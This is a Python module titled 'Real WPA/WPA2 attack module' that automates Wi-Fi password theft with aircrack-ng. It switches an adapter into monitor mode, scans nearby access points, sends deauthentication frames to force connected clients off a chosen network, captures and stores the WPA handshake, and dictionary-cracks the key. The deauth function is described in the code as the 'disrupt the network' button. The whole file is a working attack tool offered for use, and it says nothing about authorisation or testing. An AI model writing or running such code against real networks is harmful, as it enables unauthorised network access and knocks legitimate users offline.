"""Real WPA/WPA2 attack module (Linux + aircrack-ng only).

Pipeline: monitor mode -> scan -> (optional) deauth -> capture handshake
-> aircrack-ng dictionary crack. Requires a monitor-mode-capable adapter.
"""
from __future__ import annotations
import csv, os, re, shutil, subprocess, tempfile, threading, time
from dataclasses import dataclass


@dataclass
class ApInfo:
    bssid: str; channel: int; essid: str; privacy: str
    clients: int = 0; power: int = -100
    def label(self):
        return f"{self.essid or '(hidden)'}  ({self.bssid}, ch {self.channel}, {self.privacy}, {self.clients} client, {self.power} dBm)"

@dataclass
class RealWifiResult:
    found: bool; password: str | None = None
    seconds: float = 0.0; detail: str = ""

def _require(tool: str):
    if shutil.which(tool) is None:
        raise RuntimeError(f"'{tool}' not found -- Kali: sudo apt install aircrack-ng")

def list_wireless_interfaces() -> list[str]:
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True, timeout=10).stdout
        ifaces = re.findall(r"Interface\s+(\S+)", out)
    except Exception:
        ifaces = [n for n in os.listdir("/sys/class/net")
                  if os.path.isdir(f"/sys/class/net/{n}/wireless")]
    return [i for i in ifaces if not i.endswith("mon")]

def start_monitor(iface: str) -> str:
    _require("airmon-ng")
    subprocess.run(["sudo", "airmon-ng", "check", "kill"], capture_output=True, timeout=60)
    r = subprocess.run(["sudo", "airmon-ng", "start", iface], capture_output=True, text=True, timeout=60)
    text = (r.stdout or "") + (r.stderr or "")
    m = re.search(r"monitor mode (?:already )?enabled on (\S+)|enabling monitor mode on (\S+)", text)
    if m:
        return m.group(1) or m.group(2)
    cand = iface + "mon"
    if os.path.isdir(f"/sys/class/net/{cand}"):
        return cand
    if os.path.isdir(f"/sys/class/net/{iface}"):
        return iface
    raise RuntimeError(f"monitor mode failed on {iface}:\n{text.strip()}")

def stop_monitor(mon: str):
    subprocess.run(["sudo", "airmon-ng", "stop", mon], capture_output=True, timeout=60)

def scan_networks(mon: str, seconds: int = 12) -> list[ApInfo]:
    _require("airodump-ng")
    with tempfile.TemporaryDirectory() as tmp:
        prefix = os.path.join(tmp, "scan")
        proc = subprocess.Popen(["sudo", "airodump-ng", "-w", prefix, "--output-format", "csv", mon],
                                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(seconds)
        proc.terminate(); proc.wait(timeout=10)
        aps, section = {}, None
        path = prefix + "-01.csv"
        if not os.path.exists(path):
            return []
        with open(path, newline="", errors="replace") as f:
            for row in csv.reader(f):
                if not row: continue
                h = row[0].strip().lower()
                if h.startswith("bssid"): section = "ap"; continue
                if h.startswith("station mac"): section = "cl"; continue
                if section == "ap" and len(row) >= 14:
                    bssid = row[0].strip().lower()
                    if not re.match(r"([0-9a-f]{2}:){5}[0-9a-f]{2}$", bssid): continue
                    try: power = int(row[8].strip())
                    except ValueError: power = -100
                    aps[bssid] = ApInfo(bssid, _int(row[3]), row[13].strip(), row[5].strip(), 0, power)
                elif section == "cl" and len(row) > 5:
                    b = row[0].strip().lower()
                    if re.match(r"([0-9a-f]{2}:){5}[0-9a-f]{2}$", b):
                        ap = row[5].strip().lower()
                        if ap in aps: aps[ap].clients += 1
        return sorted(aps.values(), key=lambda a: (-a.power, a.essid.lower()))

def _int(x):
    try: return int(float(x))
    except (ValueError, TypeError): return 0

def deauth_clients(mon: str, bssid: str, count: int = 5, on_event=None) -> bool:
    """The explicit 'disrupt the network' button: aireplay-ng deauth —
    knocks associated clients off so they reassociate and a fresh WPA
    handshake can be captured."""
    _require("aireplay-ng")
    if on_event: on_event(f"deauth x{count} -> {bssid} (clients will reconnect, generating handshakes)")
    r = subprocess.run(["sudo", "aireplay-ng", "-0", str(count), "-a", bssid, mon],
                       capture_output=True, text=True, timeout=60)
    return r.returncode == 0

def capture_handshake(mon: str, bssid: str, channel: int, essid: str,
                      timeout: int = 90, on_event=None) -> str | None:
    _require("airodump-ng")
    with tempfile.TemporaryDirectory() as tmp:
        prefix = os.path.join(tmp, "hs")
        say = (lambda m: on_event(m)) if on_event else (lambda m: None)
        say(f"capturing ch {channel} for {bssid} -- waiting for a handshake ...")
        proc = subprocess.Popen(["sudo", "airodump-ng", "-c", str(channel), "--bssid", bssid, "-w", prefix, mon],
                                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, bufsize=1)
        cap_path = prefix + "-01.cap"
        start = time.time()
        try:
            for line in proc.stdout:
                if f"WPA handshake: {bssid}" in line:
                    say("WPA handshake captured!")
                    break
                if time.time() - start > timeout:
                    say("timed out -- press 'Disrupt network (deauth)' while capturing, or try again")
                    break
        finally:
            proc.terminate(); proc.wait(timeout=10)
        if os.path.exists(cap_path) and has_handshake(cap_path, bssid):
            keep = os.path.join(os.path.expanduser("~"), "SecureVoice_captures")
            os.makedirs(keep, exist_ok=True)
            dest = os.path.join(keep, f"hs_{(essid or 'hidden').replace(' ', '_')}_{time.strftime('%Y%m%d_%H%M%S')}.cap")
            shutil.copy(cap_path, dest)
            return dest
        return None

def has_handshake(cap: str, bssid: str) -> bool:
    try:
        r = subprocess.run(["aircrack-ng", "-b", bssid, cap], capture_output=True, text=True, timeout=60)
        return "handshake" in (r.stdout or "").lower()
    except Exception:
        return False

def crack_handshake(cap_path: str, bssid: str, wordlist: str,
                    on_event=None, stop_event=None) -> RealWifiResult:
    _require("aircrack-ng")
    say = (lambda m: on_event(m)) if on_event else (lambda m: None)
    if not os.path.exists(wordlist):
        return RealWifiResult(False, detail=f"wordlist not found: {wordlist}")
    if not has_handshake(cap_path, bssid):
        return RealWifiResult(False, detail="no complete WPA handshake in this capture")
    say(f"aircrack-ng running with {os.path.basename(wordlist)} ...")
    start = time.perf_counter()
    # aircrack-ng prints "KEY FOUND! [ <key> ]" to its normal stdout the
    # moment a match is found, with no need for -l (which writes to a
    # FILE, not stdout, and isn't how the key is recovered here) -- so a
    # single regex against the live output is the whole mechanism, no
    # fallback heuristic over trailing lines required.
    proc = subprocess.Popen(["sudo", "aircrack-ng", "-w", wordlist, "-b", bssid, cap_path],
                            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, bufsize=1)
    tail, found = [], None
    for line in proc.stdout:
        line = line.rstrip()
        if line: tail.append(line); tail = tail[-30:]
        m = re.search(r"KEY FOUND! \[\s*(.+?)\s*\]", line)
        if m:
            found = m.group(1); break
        if stop_event is not None and stop_event.is_set():
            proc.terminate(); break
    elapsed = time.perf_counter() - start
    if found:
        say(f"KEY FOUND: {found}")
        return RealWifiResult(True, found, elapsed, "\n".join(tail))
    return RealWifiResult(False, seconds=elapsed, detail="\n".join(tail[-6:]) or "stopped/not in wordlist")
